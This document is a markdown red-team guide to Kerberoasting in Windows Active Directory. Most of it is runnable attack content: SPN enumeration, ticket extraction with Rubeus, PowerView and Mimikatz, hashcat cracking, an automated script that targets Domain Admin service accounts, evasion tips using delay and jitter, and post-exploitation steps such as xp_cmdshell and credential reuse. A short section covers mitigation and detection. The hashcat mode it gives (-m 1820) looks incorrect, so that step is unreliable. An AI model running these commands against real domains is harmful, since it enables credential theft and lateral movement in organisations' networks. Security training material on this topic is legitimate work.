### Windows-Based Kerberoasting: Comprehensive Guide

Kerberoasting is a critical technique in penetration testing and red team operations for extracting service account credentials from Active Directory (AD) using Kerberos protocol. This guide provides an in-depth look into the various methods, tools, and strategies to perform Kerberoasting on Windows-based environments.

---

## 🚀 Overview of Kerberoasting

Kerberoasting involves requesting Service Principal Name (SPN) tickets for service accounts from a domain controller and then cracking these tickets offline. The goal is to obtain plaintext passwords or passphrases that can be used to authenticate as the compromised service account.

### Key Concepts
- **Service Account**: A user account in AD dedicated to running services.
- **SPN (Service Principal Name)**: Identifies a specific service instance on a host machine.
- **TGS (Ticket Granting Service)**: Issues tickets for accessing resources within the domain.
- **Kerberos Ticket**: Contains encrypted credentials used for authentication.

---

## 🛠️ Tools and Techniques

### 1. Enumeration of SPNs
#### Built-in Tools
```cmd
setspn.exe -Q * /domain:INLANEFREIGHT.LOCAL > spn_list.txt
```

#### PowerShell (PowerView)
```powershell
Import-Module .\PowerView.ps1
Get-DomainUser * -spn | Select-Object samaccountname, serviceprincipalname
```

### 2. Extracting Kerberos Tickets

#### Rubeus
Rubeus is a powerful tool for extracting and manipulating Kerberos tickets.

```cmd
.\Rubeus.exe kerberoast /nowrap > tickets.txt
```

#### Mimikatz
Mimikatz can also be used to extract SPN tickets from memory or the ticket cache.

```powershell
Invoke-Mimikatz -Command '"kerberos::list"'
```

### 3. Cracking Kerberos Tickets

#### Hashcat
Hashcat is a popular tool for cracking various types of hashes, including Kerberos tickets.

```bash
hashcat -m 1820 --force hash.txt /usr/share/wordlists/rockyou.txt
```

---

## 🛡️ Mitigation and Detection Strategies

### Defensive Measures
- **Managed Service Accounts (MSA/gMSA)**: Use accounts with automatically rotated complex passwords.
- **Strong Passwords**: Enforce strong, long passphrases for service accounts.
- **Regular Rotation**: Implement frequent password changes for service accounts.
- **Minimal Privileges**: Ensure service accounts have only necessary privileges.

### Detection Strategies
Monitor Kerberos-related events in the Security Event Log:
```cmd
# Enable auditing
auditpol /set /category:"Kerberos Service Ticket Operations" /success:enable

# Monitor event IDs
wevtutil qe Security /q:"*[System/EventID=4769 or System/EventID=4770]" -f:text > kerberos_events.txt
```

### Group Policy Configuration
Disable RC4 encryption:
```cmd
gpedit.msc -> Computer Configuration -> Policies -> Windows Settings -> Security Settings -> Local Policies -> Security Options
"Network security: Configure encryption types allowed for Kerberos"
Remove: RC4_HMAC_MD5, RC4_HMAC_DEFAULT
Keep: AES128_CTS_HMAC_SHA1_96, AES256_CTS_HMAC_SHA1_96
```

---

## 📊 Advanced Techniques and Automation

### Stealth Considerations
Use built-in tools to blend in:
```cmd
setspn.exe -Q * > spn_list.txt
powershell "Get-DomainUser * -SPN | Select-Object samaccountname, serviceprincipalname"
```

Rubeus with timing controls:
```cmd
.\Rubeus.exe kerberoast /delay:10000 /jitter:25 /nowrap
```

### LDAP Filter Examples
Target specific high-value accounts:
```cmd
.\Rubeus.exe kerberoast /ldapfilter:'(admincount=1)' /nowrap
```

Combine multiple conditions:
```cmd
.\Rubeus.exe kerberoast /ldapfilter:'(&(admincount=1)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' /nowrap
```

### Automation Script Example
Automated Kerberoasting script:
```powershell
$outputDir = "C:\temp\kerberoast"
New-Item -Path $outputDir -ItemType Directory -Force

# Enumerate SPNs
Write-Host "[+] Enumerating SPNs..."
$spnUsers = Get-DomainUser * -SPN | Select-Object samaccountname, serviceprincipalname, memberof

# Target high-value accounts first
$highValue = $spnUsers | Where-Object {$_.memberof -match "Domain Admins|Enterprise Admins"}

if ($highValue) {
    Write-Host "[!] Found high-value SPN accounts:"
    $highValue | ForEach-Object {
        Write-Host "  $($_.samaccountname) - $($_.serviceprincipalname)"
        
        # Extract ticket
        $ticket = Get-DomainUser -Identity $_.samaccountname | Get-DomainSPNTicket -Format Hashcat
        $ticket.Hash | Out-File "$outputDir\$($_.samaccountname)_hash.txt"
    }
}

# Extract all tickets
Write-Host "[+] Extracting all SPN tickets..."
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv "$outputDir\all_tickets.csv" -NoTypeInformation

Write-Host "[+] Results saved to: $outputDir"
```

---

## ⚡ Quick Reference Commands

### Essential Windows Kerberoasting Workflow
```cmd
# 1. Enumerate SPNs
setspn.exe -Q */*

# 2. PowerView enumeration
Get-DomainUser * -SPN | Select-Object samaccountname, serviceprincipalname

# 3. Rubeus statistics
.\Rubeus.exe kerberoast /stats

# 4. Target high-value accounts
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap

# 5. Extract specific tickets
.\Rubeus.exe kerberoast /user:TARGET_USER /nowrap

# 6. Save all tickets
.\Rubeus.exe kerberoast /outfile:tickets.txt /nowrap
```

### Tool Comparison Matrix

| **Method** | **Stealth** | **Speed** | **Features** | **Requirements** |
|------------|-------------|-----------|--------------|------------------|
| **setspn + PowerShell + Mimikatz** | High | Slow | Manual control | Built-in tools |
| **PowerView** | Medium | Fast | Good filtering | PowerShell module |
| **Rubeus** | Low | Very Fast | Extensive features | External binary |

---

## 🔑 Key Takeaways

### Windows Kerberoasting Advantages
- **Multiple Approaches**: From manual to fully automated.
- **Native Tool Integration**: Built-in Windows tools for stealth.
- **Advanced Filtering**: Sophisticated targeting capabilities.
- **Encryption Control**: Ability to manipulate ticket encryption types.
- **Memory Access**: Direct ticket extraction from LSASS.

### Strategic Considerations
- **Encryption Types**: RC4 vs AES dramatically affects cracking time.
- **Target Prioritization**: Focus on admincount=1 and Domain Admin group members.
- **Stealth vs Speed**: Balance tool choice with detection risk.
- **Environmental Factors**: Windows Server version affects encryption downgrade attacks.

### Operational Notes
- **Windows Server 2019**: Encryption downgrade attacks don't work.
- **AES vs RC4**: 4+ minutes vs 4 seconds cracking time difference.
- **Detection Risk**: Rubeus generates more logs than manual methods.
- **Timing Controls**: Use delay and jitter for stealth operations.

### Post-Exploitation Opportunities
- **SQL Server Access**: Use MSSQL service accounts for xp_cmdshell.
- **RDP/WinRM Access**: Test cracked credentials across domain systems.
- **File Share Access**: Service accounts often have broad file system rights.
- **Additional SPNs**: Service accounts may have multiple SPNs registered.

---

*Windows-based Kerberoasting provides the most comprehensive and feature-rich approach to this attack, offering everything from stealthy manual techniques to powerful automated frameworks that can extract and process tickets at scale.*